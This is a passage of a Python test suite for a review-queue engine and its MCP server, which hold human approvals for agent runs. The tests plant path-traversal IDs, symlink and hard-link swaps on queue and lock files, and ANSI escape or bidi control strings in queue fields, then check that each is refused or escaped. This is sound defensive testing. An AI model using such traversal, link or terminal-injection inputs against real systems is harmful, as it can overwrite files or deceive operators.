        for run_id, expiry in (("../planted/fake", "never"), ("../planted/fake", "2020-01-01T00:00:00Z"), (shell, "never")):
            planted = self.engine.record_path(run_id)
            run = json.loads(record.read_text())
            planted.write_text(json.dumps(dict(run, runId=shell, pending=dict(run["pending"], expiresAt=expiry))))
            path.write_text(json.dumps(dict(item, source=dict(item["source"], runId=run_id))))
            before = {p: p.read_bytes() for p in self.tmp.rglob("*") if p.is_file()}
            with self.subTest(run_id=run_id, expiry=expiry):
                with self.assertRaises(engine.ItemUnreadable) as all_items:
                    self.engine.items(None)
                with self.assertRaises(engine.EngineError) as answered:
                    self.engine.answer_item(item["id"], "approved")
                shown = [bad["problem"] for bad in self.engine.readable_items(None)[1]]
                self.assertEqual(self.engine.item(item["id"])["source"]["runId"], run_id, "show prints it as it is")
                for text in (str(all_items.exception), str(answered.exception), *shown):
                    self.assertNotIn("evil", text)
                self.assertIn("names no run", " ".join(shown))
                self.assertEqual({p: p.read_bytes() for p in self.tmp.rglob("*") if p.is_file()}, before)
            planted.unlink()

    def test_an_item_whose_id_isnt_its_own_writes_nothing(self):
        for name in ("a" * 64, "b" * 64):
            (self.engine.queue_dir / f"{name}.json").unlink()
        waiting, other = self.run_, self.paused([BLAST])
        self.engine.cancel(other["runId"])
        closed = json.loads(self.engine.item_path(other["pending"]["id"]).read_text())
        outside = self.tmp / "outside.json"
        outside.write_text("{}")
        planted = self.engine.queue_dir / ("9" * 64 + ".json")
        for item_id in (f"sha256:../runs/{waiting['runId']}", "sha256:../outside", f"sha256:{self.tmp}/outside",
                        waiting["pending"]["id"], self.team["id"], "plain", "", "sha256:", "sha256:" + "9" * 63, "sha256:" + "9" * 65, 5, None):
            for run_id in (other["runId"], waiting["runId"]):
                planted.write_text(json.dumps(dict(closed, id=item_id, status="open", answer=None,
                                                   source=dict(closed["source"], runId=run_id))))
                before = {p: p.read_bytes() for p in self.tmp.rglob("*") if p.is_file()}
                with self.subTest(id=item_id, run=run_id == other["runId"]):
                    with self.assertRaisesRegex(engine.ItemUnreadable, planted.name):
                        self.engine.items(None)
                    self.assertEqual([planted.name], [bad["file"] for bad in self.engine.readable_items(None)[1]])
                    with self.assertRaises(engine.EngineError):
                        self.engine.answer_item("9" * 64, "approved")
                    self.assertEqual({p: p.read_bytes() for p in self.tmp.rglob("*") if p.is_file()}, before)
        planted.write_text(json.dumps(dict(closed, id=waiting["pending"]["id"], status="open", answer=None)))
        with self.assertRaisesRegex(engine.ItemUnreadable, "its ID isn't the one its file is named for"):
            self.engine.item("9" * 64)
        for bad in ("sha256:../x", "sha256:" + "9" * 64 + "/../x", "sha256:" + "9" * 64 + "\n", "plain", "", None, "sha256:" + "A" * 64):
            with self.assertRaises(engine.EngineError):
                self.engine.item_path(bad)
        planted.unlink()
        self.engine.answer_item(waiting["pending"]["id"], "approved")  # the run it would have closed still takes one
        self.assertEqual("approved", self.engine.load(waiting["runId"])["steps"]["send"]["approval"]["decision"])

    def test_a_link_put_in_the_queue_sends_no_write_elsewhere(self):
        waiting, other = self.run_, self.paused([BLAST])
        path, target = self.engine.item_path(other["pending"]["id"]), self.engine.record_path(waiting["runId"])
        given = path.read_text()
        self.engine.cancel(other["runId"])
        before, missing = target.read_bytes(), self.tmp / "missing.json"
        for name, link in (("symbolic", lambda p: p.symlink_to(target)), ("hard", lambda p: os.link(target, p)),
                           ("dangling", lambda p: p.symlink_to(missing))):
            for planted in (path.with_suffix(".json.tmp"), path):
                with self.subTest(link=name, at=planted.name[64:]):
                    path.unlink()
                    if planted != path:
                        path.write_text(given)  # open again, so listing it closes it
                    link(planted)
                    if planted == path:
                        self.engine.write(path, json.loads(given))
                    self.assertEqual("answered", self.engine.item(other["pending"]["id"])["status"])
                    self.assertEqual(before, target.read_bytes())
                    self.assertFalse(missing.exists())
                    self.assertFalse(path.is_symlink())
                    path.with_suffix(".json.tmp").unlink(missing_ok=True)
        self.engine.answer_item(waiting["pending"]["id"], "approved")

    def test_a_write_is_on_disk_before_it_takes_the_items_name(self):
        done = []
        with mock.patch.object(engine.os, "fsync", side_effect=lambda fd: done.append("flushed")), \
                mock.patch.object(engine.os, "replace", side_effect=lambda a, b: done.append("renamed")):
            self.engine.write(self.tmp / "x.json", {})
        self.assertEqual(["flushed", "renamed"], done)

    def test_a_write_takes_no_name_that_is_there_and_leaves_none_behind(self):
        path = self.tmp / "x.json"
        taken, other = self.tmp / f"x.json.{'0' * 32}.tmp", self.tmp / "other"
        other.write_text("kept")
        taken.symlink_to(other)
        with mock.patch.object(engine.uuid, "uuid4", return_value=mock.Mock(hex="0" * 32)), \
                self.assertRaises(FileExistsError):
            self.engine.write(path, {})
        self.assertEqual("kept", other.read_text())
        taken.unlink()
        with self.assertRaises(TypeError):
            self.engine.write(path, {"a": object()})
        self.assertEqual([], list(self.tmp.glob("x.json*")))
        path.mkdir()
        with self.assertRaises(OSError):
            self.engine.write(path, {})
        self.assertEqual([path], list(self.tmp.glob("x.json*")))

    @unittest.skipUnless(hasattr(os, "O_NOFOLLOW"), "needs a flag Windows lacks")
    def test_a_lock_that_is_a_link_is_refused(self):
        lock, cancel = self.engine.queue_dir / ".lock", self.engine.cancel_path(self.run_["runId"])
        lock.unlink(missing_ok=True)
        lock.symlink_to(cancel)
        with self.assertRaisesRegex(engine.EngineError, "queue lock"):
            self.engine.drift({"passport": "barry", "version": 1, "sha256": "e" * 64}, "r", {})
        self.assertFalse(cancel.exists())

    def test_show_warns_of_a_malformed_item(self):
        with contextlib.redirect_stdout(io.StringIO()) as out:
            review_queue.cmd_show(argparse.Namespace(id=self.bad_source), self.engine)
        self.assertIn("warning: it is malformed: its source has no package", out.getvalue())

    def test_an_answered_item_isnt_marked_as_edited(self):
        agent = {"passport": "barry", "version": 8, "sha256": "e" * 64}
        for item in (self.engine.drift(agent, "r", {}), self.engine.quality_request(
                {"quality": "q", "version": 1}, "sha256:" + "e" * 64, "u", {}), self.engine.package_request(
                {"name": "p", "version": "1.0.0"}, "sha256:" + "f" * 64, "u", "shared", "the web team", {}), self.team):
            with self.subTest(kind=item["kind"]):
                answered = self.engine.answer_item(item["id"], "approved")
                self.assertEqual("answered", answered["status"])
                self.assertIsNone(self.engine.edited(answered))
                self.assertNotIn("edited", review_queue.line(answered))

    def test_nothing_in_a_queue_file_reaches_the_terminal_as_a_control(self):
        self.assertEqual(review_queue.plain("a\x1b[8mb\nc\u202ed\x9b\ud800 é"), "a\\x1b[8mb\\nc\\u202ed\\x9b\\ud800 é")
        for name in ("d" * 64, "e" * 64):
            self.engine.item_path("sha256:" + name).write_text(json.dumps(
                {"id": "sha256:" + name, "kind": "team", "status": "open", "createdAt": "2026-12-12T00:00:00Z", "expiresAt": None,
                 "source": {"team": "a\x1b[8m", "version": 1, "config": "c", "use": "u", "tenant": "t\x1b[8m"}, "present": {}}
                if name[0] == "d" else {"id": "x\x1b[8m"}))
        self.engine.item_path("sha256:" + "f" * 64).write_text(json.dumps(
            {"id": "sha256:" + "f" * 64, "kind": "approval", "status": "open", "createdAt": "2026-12-12T00:00:00Z",
             "expiresAt": None, "present": {}, "source": {"runId": "\x1b[8m", "step": "s"}}))
        (self.engine.queue_dir / "x\x1b[8m.json").write_text("{")
        with contextlib.redirect_stdout(io.StringIO()) as out:
            review_queue.cmd_list(argparse.Namespace(all=True), self.engine)
        self.assertIn("unreadable queue file x\\x1b[8m.json", out.getvalue())
        self.assertNotIn("\x1b", out.getvalue())
        self.assertIn("team a\\x1b[8m v1", out.getvalue())
        self.assertIn("edited since it was asked", out.getvalue())
        self.start()
        notes = self.request("tools/call", {"name": "list_items", "arguments": {}})["content"][1:]
        self.assertIn("unreadable queue file x\\x1b[8m.json", "\n".join(n["text"] for n in notes))
        self.assertNotIn("\x1b", "".join(n["text"] for n in notes))
        forged = "drift\nunreadable queue file: \x1b[8m"
        self.engine.item_path("sha256:" + "d" * 64).write_text(json.dumps(
            {"id": "sha256:" + "d" * 64, "kind": forged, "status": "open", "createdAt": "2026-12-12T00:00:00Z", "expiresAt": None,
             "agent": None, "source": {"runId": "none"}, "present": {}}))
        resources = self.request("resources/list")["resources"]
        self.assertTrue(any(r["name"].startswith("drift\\nunreadable") for r in resources), resources)
        self.assertTrue(all(c.isprintable() for r in resources for c in r["name"] + r["uri"]), resources)
        self.assertEqual("no resource x\\x1b[8m", self.request("resources/read", {"uri": "x\x1b[8m"})["message"])
        self.assertIn("\\x1b[8m", self.call("show_item", id="x\x1b[8m")[0])

    def test_nothing_an_answer_or_a_refusal_prints_is_a_control(self):
        for error in (engine.EngineError("a\nb\x1b[8m"), ValueError("a\nb\x1b[8m")):
            with mock.patch.object(self.engine, "item", side_effect=error), contextlib.redirect_stderr(io.StringIO()):
                result = queue_mcp.Server(self.engine).call("show_item", {"id": "x"})
            self.assertTrue(result["isError"])
            self.assertTrue(result["content"][0]["text"].endswith("a\\nb\\x1b[8m"), result)
        out = io.StringIO()
        with mock.patch.object(self.engine, "readable_items", side_effect=ValueError("a\nb\x1b[8m")), \
                contextlib.redirect_stderr(io.StringIO()):
            queue_mcp.Server(self.engine, stdout=out).handle({"id": 1, "method": "resources/list"})
        self.assertEqual("internal error: ValueError: a\\nb\\x1b[8m", json.loads(out.getvalue())["error"]["message"])
        lines = []
        self.engine.log = lines.append
        item = self.engine.new_item("team", {"team": "a\nb\x1b[8m", "version": 1, "config": "sha256:" + "c" * 64,
                                             "use": "u", "tenant": "t"}, {}, None, lambda item_id: None)
        self.engine.answer_item(item["id"], "approved")
        self.assertEqual([f"approve team a\\nb\\x1b[8m {item['id']}"], lines)

        def refuse(args, e):
            raise engine.EngineError("held: no\nrefused: x\x1b[8m")
        with mock.patch.dict(engine.COMMANDS, status=refuse), self.assertRaises(SystemExit) as stop, \
                mock.patch("sys.argv", ["run.py", "--state-dir", str(self.tmp / "runs"), "status", "x"]):
            engine.main()
        self.assertEqual("held: no\\nrefused: x\\x1b[8m", stop.exception.code)

    def test_the_mcp_server_shows_nothing_of_an_item_with_no_id(self):
        drift = self.engine.drift({"passport": "barry", "version": 8, "sha256": "e" * 64}, "r", {"summary": "fell"})
        self.edit(drift["id"], lambda item: item.pop("id"))
        self.start()
        text, error = self.call("show_item", id=drift["id"])
        self.assertTrue(error)
        self.assertIn("its ID isn't the one its file is named for", text)
        self.assertNotIn("fell", text)

    def test_the_mcp_lists_survive_a_corrupt_file(self):
        self.start()
        result = self.request("tools/call", {"name": "list_items", "arguments": {}})
        self.assertFalse(result.get("isError", False))
        listed = [i["id"] for i in json.loads(result["content"][0]["text"])]
        self.assertEqual(sorted(self.good + [self.bad_source]), sorted(listed))
        notes = "\n".join(c["text"] for c in result["content"][1:])
        self.assertIn(f"unreadable queue file {'a' * 64}.json", notes)
        self.assertIn(f"unreadable queue file {'b' * 64}.json", notes)
        uris = [r["uri"] for r in self.request("resources/list")["resources"]]
        self.assertEqual(3, len(uris))
        error = self.request("resources/read", {"uri": "queue://items/" + "a" * 64})
        self.assertIn("isn't valid JSON", error["message"])
        self.assertEqual({}, self.request("ping"))

    def test_the_mcp_server_survives_an_item_it_cant_answer_and_serves_the_next_request(self):
        self.edit(self.team["id"], lambda item: (item.pop("present"), item.pop("agent")))
        self.start()
        self.elicited = None
        text, is_error = self.call("answer_item", id=self.team["id"], reply={"action": "accept"})
        self.assertTrue(is_error)
        self.assertIn("is malformed (it has no present), so it can't be answered", text)
        self.assertIsNone(self.elicited)  # refused before the person was asked
        drift = self.engine.drift({"passport": "barry", "version": 8, "sha256": "e" * 64}, "eval_1", {})
        self.edit(drift["id"], lambda item: item.update(present=[], source=dict(item["source"], result="eval_9")))
        text, _ = self.call("answer_item", id=drift["id"], reply={"action": "accept"})
        self.assertIn("ask-again eval_1, which makes", text)  # by the log, not by what the item says now
        record = self.engine.record_path(self.run_["runId"])
        record.write_text("{not json")  # an unexpected failure: the approval's run record is corrupt
        text, is_error = self.call("show_item", id=self.run_["pending"]["id"])
        self.assertTrue(is_error)
        self.assertIn("can't be brought up to date with its run (JSONDecodeError)", text)
        self.assertEqual({}, self.request("ping"))
        self.assertIn(self.team["id"], self.call("show_item", id=self.team["id"])[0])

    def test_a_malformed_item_is_never_answered(self):
        for change in (lambda item: item.update(present=None), lambda item: item["source"].pop("config")):
            self.edit(self.team["id"], change)
            with self.assertRaisesRegex(engine.EngineError, "is malformed .*, so it can't be answered"):
                self.engine.answer_item(self.team["id"], "approved")
            self.assertEqual("open", json.loads(self.engine.item_path(self.team["id"]).read_text())["status"])
            self.edit(self.team["id"], lambda item: item.update(present={"owner": "usr_owner"},
                                                                 source=self.team["source"]))
        with self.assertRaisesRegex(engine.EngineError, "isn't valid JSON"):
            self.engine.answer_item("a" * 64, "approved")

    def test_the_refusal_says_what_to_do_by_kind(self):
        """#547: an approval or an escalation is held by its run; a team, quality or package
        item is named in the audit log, so only a restore clears it, unless only its status
        is broken (#549); a drift item is asked about again, and only a flag that holds nothing
        can be dropped."""
        def refusal(item_id):
            with self.assertRaises(engine.EngineError) as caught:
                self.engine.answer_item(item_id, "approved")
            return str(caught.exception)
        approval, run_id = self.run_["pending"]["id"], self.run_["runId"]
        self.edit(approval, lambda item: item.update(present=None))
        open_advice = (f"answer it through its run, which holds what it waits on: see it with run.py status "
                       f"{run_id}, then run.py approve {run_id} --id {approval} or run.py deny {run_id} --id "
                       f"{approval} --reason TEXT, giving run.py the same --state-dir and --audit as the queue, "
                       f"before the command; or cancel the run (run.py cancel {run_id}) or let it expire")
        self.assertIn(open_advice, refusal(approval))
        for status in (None, 5):  # #549: a status it can't read isn't settled: the run is still waiting
            self.edit(approval, lambda item: item.update(status=status))
            with self.subTest(status=status):
                self.assertIn(open_advice, refusal(approval))
                self.assertEqual("input_required", self.engine.load(run_id)["status"])
        self.edit(approval, lambda item: item.update(status="open"))
        self.engine.approve(run_id, item_id=approval)  # the advice works: the run takes the answer
        self.assertEqual("approved", self.engine.load(run_id)["steps"]["send"]["approval"]["decision"])
        answered = json.loads(self.engine.item_path(approval).read_text())
        self.assertEqual("answered", answered["status"])
        self.assertEqual(f"its run already holds its outcome (run.py status {run_id}), so its file can be fixed or "
                         "left as it is", engine.advice(answered))
        escalation = dict(answered, kind="escalation", status="open", source={"runId": run_id, "ask": "a1"},
                          present={"values": {}})
        self.assertIn(f"cancel its run (run.py cancel {run_id})", engine.advice(escalation))
        self.assertIn("removing the file drops nothing", engine.advice(escalation))
        self.assertIn("its run already holds its outcome", engine.advice(dict(escalation, status="expired")))
        for status in (None, 5, ["answered"]):
            self.assertIn("fix its file and answer it here", engine.advice(dict(escalation, status=status)))
        team = self.engine.team_request({"team": "triage", "version": 1}, "sha256:" + "d" * 64,
                                        "Triage more bugs", "acme", {"owner": "usr_owner"})
        self.edit(team["id"], lambda item: item.update(status=5))  # #549: its ID still matches its contents
        self.assertIn("so it can't be answered here: its ID still matches its contents, so its status can be set "
                      "back in place, to \"answered\" if it carries an answer, or \"open\" if not; if its answer "
                      "was changed too, restore it from a copy", refusal(team["id"]))
        self.edit(team["id"], lambda item: item.update(answer={"decision": "approved"}))  # #551: answer edited too
        self.assertIn("if its answer was changed too, restore it from a copy", refusal(team["id"]))
        self.edit(self.team["id"], lambda item: item.update(present=None))
        self.assertIn("so it can't be answered here: restore it from a copy, written back unchanged",
                      refusal(self.team["id"]))
        self.assertIn("editing or removing it holds every use of its configuration, and asking again doesn't "
                      "clear that", refusal(self.team["id"]))
        self.edit(self.team["id"], lambda item: item.update(present=self.team["present"], status=5, source={}))
        self.assertEqual(engine.RESTORE, engine.advice(json.loads(self.engine.item_path(self.team["id"]).read_text())))
        for kind in ("quality", "package"):
            for status in ("open", "answered"):
                self.assertEqual(engine.RESTORE, engine.advice({"kind": kind, "status": status, "source": {}}))
        for finding, expected in (("drift", "trust_eval.py ask-again eval_2026-12-01, which makes a new item"),
                                  (None, "trust_eval.py ask-again eval_2026-12-01, which makes a new item"),
                                  ("not-run", "trust_eval.py ask-again eval_2026-12-01 --finding not-run, which"),
                                  ("cost", "remove it to drop the flag, which holds nothing back"),
                                  ("unconfirmed-miss", "remove it to drop the flag")):
            drift = self.engine.drift({"passport": "barry", "version": 8, "sha256": "e" * 64}, "eval_2026-12-01",
                                      {"baseline": 12, "runs": [9]}, finding=finding or "drift")
            self.edit(drift["id"], lambda item: (item.update(present=None),
                                                 finding is None and item["source"].pop("finding")))
            with self.subTest(finding=finding):
                self.assertIn(expected, refusal(drift["id"]))
        self.assertEqual(engine.CAUTION, engine.advice({"kind": "drift", "status": "open", "source": {}}))
        for finding in ("drift", "not-run", "cost"):  # a malformed one whose answer can't be read holds every agent
            self.assertEqual(engine.RESTORE_DRIFT, engine.advice(
                {"kind": "drift", "status": "open", "source": {"result": "r", "finding": finding}, "answer": "no"}))
        answered_cost = {"kind": "drift", "status": "answered", "source": {"finding": "cost"}}
        self.assertEqual(engine.CAUTION, engine.advice(answered_cost))
        for broken in ({}, {"kind": "approval"}, {"kind": "approval", "status": "open", "source": {"runId": "run_x"}},
                       None, [], "x"):
            self.assertEqual(engine.CAUTION, engine.advice(broken))

    def test_a_stale_status_is_directed_by_its_run(self):
        """#551: an approval or an escalation whose status is text but not open is refused as
        not open, and the refusal asks its run: one still waiting gets the open item's advice,
        and any other is told it holds the outcome."""
        def refusal(item_id):
            with self.assertRaises(engine.EngineError) as caught:
                self.engine.answer_item(item_id, "approved")
            return str(caught.exception)
        approval, run_id = self.run_["pending"]["id"], self.run_["runId"]
        for status in ("answered", "expired", "bogus", ""):
            self.edit(approval, lambda item: item.update(status=status))
            with self.subTest(status=status):
                message = refusal(approval)
                self.assertIn(f"only an open item can be answered, but its run is still waiting on it, so its "
                              f"status is stale: answer it through its run, which holds what it waits on: see it "
                              f"with run.py status {run_id}", message)
                self.assertEqual("input_required", self.engine.load(run_id)["status"])
        self.edit(approval, lambda item: item.update(status="answered"))
        self.start()
        text, error = self.call("answer_item", id=approval)  # the MCP server says the same
        self.assertTrue(error)
        self.assertIn("but its run is still waiting on it, so its status is stale: answer it through its run", text)
        self.engine.approve(run_id, item_id=approval)  # the advice works on a stale item too
        self.assertEqual("approved", self.engine.load(run_id)["steps"]["send"]["approval"]["decision"])
        self.assertTrue(refusal(approval).endswith(f"only an open item can be answered; its run already holds its "
                                                   f"outcome (run.py status {run_id})"))
        run = self.engine.open("loop")
        self.engine.escalate(run, "q", "Go ahead?")
        escalation = next(i for i in self.engine.readable_items()[0] if i["kind"] == "escalation")
        self.edit(escalation["id"], lambda item: item.update(status="answered"))
        self.assertIn("but its run is still waiting on it, so its status is stale: fix its file and answer it here",
                      refusal(escalation["id"]))
        self.edit(self.team["id"], lambda item: item.update(status="answered"))
        self.assertTrue(refusal(self.team["id"]).endswith("only an open item can be answered"))

    def test_a_stale_status_with_a_broken_run_is_still_a_refusal(self):
        """#551, Patricia: asking the run never turns the refusal into a crash. A run record
        it can't read, a pending that isn't an object, or a run ID that isn't one leaves the
        plain refusal; a wait that ran out says so rather than calling the run waiting."""
        approval, run_id = self.run_["pending"]["id"], self.run_["runId"]
        self.edit(approval, lambda item: item.update(status="answered"))
        record = self.engine.record_path(run_id)
        good = record.read_text()
        plain = f"item {approval} is answered; only an open item can be answered"
        for broken in ("{not json", "[]", json.dumps(dict(json.loads(good), pending="x")),
                       json.dumps(dict(json.loads(good), pending=[1]))):
            record.write_text(broken)
            with self.subTest(record=broken[:12]):
                with self.assertRaises(engine.EngineError) as caught:
                    self.engine.answer_item(approval, "approved")
                self.assertTrue(str(caught.exception).startswith(plain), str(caught.exception))
                self.assertNotIn("its status is stale", str(caught.exception))
        record.write_text("{not json")
        self.start()
        text, error = self.call("answer_item", id=approval)  # over MCP: a refusal, not "may have been recorded"
        self.assertTrue(error)
        self.assertEqual(plain, text)
        record.write_text(good)
        outside = self.engine.record_path(run_id).parent.parent / "outside.json"  # #558: makes the guard count
        outside.write_text(json.dumps(dict(json.loads(good), runId="../outside")))
        for odd in ("../outside", 5, None):
            with self.subTest(run_id=odd):
                self.assertEqual("", self.engine.stale(dict(json.loads(self.engine.item_path(approval).read_text()),
                                                            source={"runId": odd, "step": "send"})))
        self.later = timedelta(days=8)
        with self.assertRaises(engine.EngineError) as caught:
            self.engine.answer_item(approval, "approved")
        self.assertIn("and its run's wait on it ran out at ", str(caught.exception))
        self.assertIn(f"the run fails as expired when it's next read (run.py status {run_id})", str(caught.exception))
        self.assertEqual("input_required", self.engine.load(run_id)["status"])  # a refusal only reads

    def test_a_deep_record_or_an_unreadable_expiry_is_still_a_refusal(self):
        """#558: a run record nested past the parser's depth leaves the plain refusal, and an
        expiry time that can't be read is said so, not called waiting; answering through the
        run is refused plainly, not with a crash, and the run can still be cancelled."""
        approval, run_id = self.run_["pending"]["id"], self.run_["runId"]
        self.edit(approval, lambda item: item.update(status="answered"))
        record = self.engine.record_path(run_id)
        good = json.loads(record.read_text())
        record.write_text("[" * 100000)
        self.assertEqual("", self.engine.stale(json.loads(self.engine.item_path(approval).read_text())))
        for odd in (5, "tomorrow", "2026-01-01"):
            record.write_text(json.dumps(dict(good, pending=dict(good["pending"], expiresAt=odd))))
            with self.subTest(expiresAt=odd):
                with self.assertRaises(engine.EngineError) as caught:
                    self.engine.answer_item(approval, "approved")
                self.assertIn(f"and its run's expiry time for it can't be read ({odd!r}), so it can't be answered: "
                              f"fix the run record, or cancel the run (run.py cancel {run_id})", str(caught.exception))
                self.assertNotIn("still waiting", str(caught.exception))
                with self.assertRaises(engine.EngineError) as caught:
                    self.engine.approve(run_id, item_id=approval)
                self.assertIn("has an expiry time that can't be read", str(caught.exception))
        self.assertEqual("cancelled", self.engine.cancel(run_id)["status"])

    def test_an_unreadable_file_gets_the_caution(self):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            review_queue.cmd_list(argparse.Namespace(all=False), self.engine)
        self.assertIn(f"unreadable queue file {'a' * 64}.json: ", out.getvalue())
        self.assertIn("; fix it; removing it may drop a hold or a denial, with no answer on record", out.getvalue())

    def test_a_drift_item_from_before_findings_is_still_answered(self):
        """Drift items written before findings (#136) have no finding: each was drift, and it
        holds promotion until a person answers it (agents-hive's trust_eval.py)."""
        drift = self.engine.drift({"passport": "barry", "version": 8, "sha256": "e" * 64}, "eval_2026-12-01",
                                  {"baseline": 12, "runs": [9]})
        old = dict(drift, source={k: v for k, v in drift["source"].items() if k != "finding"})
        old["id"] = engine.check_audit.digest({k: old[k] for k in ("kind", "source", "present", "createdAt")})
        self.engine.item_path(drift["id"]).unlink()
        self.engine.write(self.engine.item_path(old["id"]), old)  # as the engine wrote one then
        drift = old
        line = review_queue.line(self.engine.item(drift["id"]))
        self.assertTrue(line.endswith("passport barry v8: drift"), line)
        self.assertIsNone(engine.malformed(self.engine.item(drift["id"])))
        self.engine.answer_item(drift["id"], "denied", reason="still below its baseline")
        self.assertEqual("answered", self.engine.item(drift["id"])["status"])

    def test_list_marks_every_item_answering_would_refuse(self):
        drift = self.engine.drift({"passport": "barry", "version": 8, "sha256": "e" * 64}, "eval_2026-12-01",
                                  {"baseline": 12, "runs": [9]})
        self.edit(drift["id"], lambda item: item.pop("agent"))
        self.assertTrue(review_queue.line(self.engine.item(drift["id"])).endswith(
            "passport barry v8: drift, malformed: it names no agent; see show"))
        escalation = dict(self.engine.item(self.team["id"]), kind="escalation",
                          source={"runId": "run_x", "ask": "a1"}, present={"values": {}})
        self.assertTrue(review_queue.line(escalation).endswith(
            "run run_x asks: (no question recorded), malformed: it presents no question; see show"))
        for item in self.engine.readable_items(None)[0]:  # well formed: its line is its summary
            if engine.malformed(item) is None:
                self.assertEqual(review_queue.summary(item), review_queue.line(item))

    def test_the_elicitation_shows_an_item_with_no_agent_key(self):
        self.edit(self.team["id"], lambda item: item.pop("agent"))  # a team item needs no agent
        self.start()
        text, is_error = self.call("answer_item", id=self.team["id"], reply={"action": "decline"})
        self.assertFalse(is_error)
        self.assertEqual("not answered: the person chose decline", text)
        self.assertIn('"agent": null', self.elicited["message"])
        self.assertEqual("open", self.engine.item(self.team["id"])["status"])


if __name__ == "__main__":
    unittest.main()
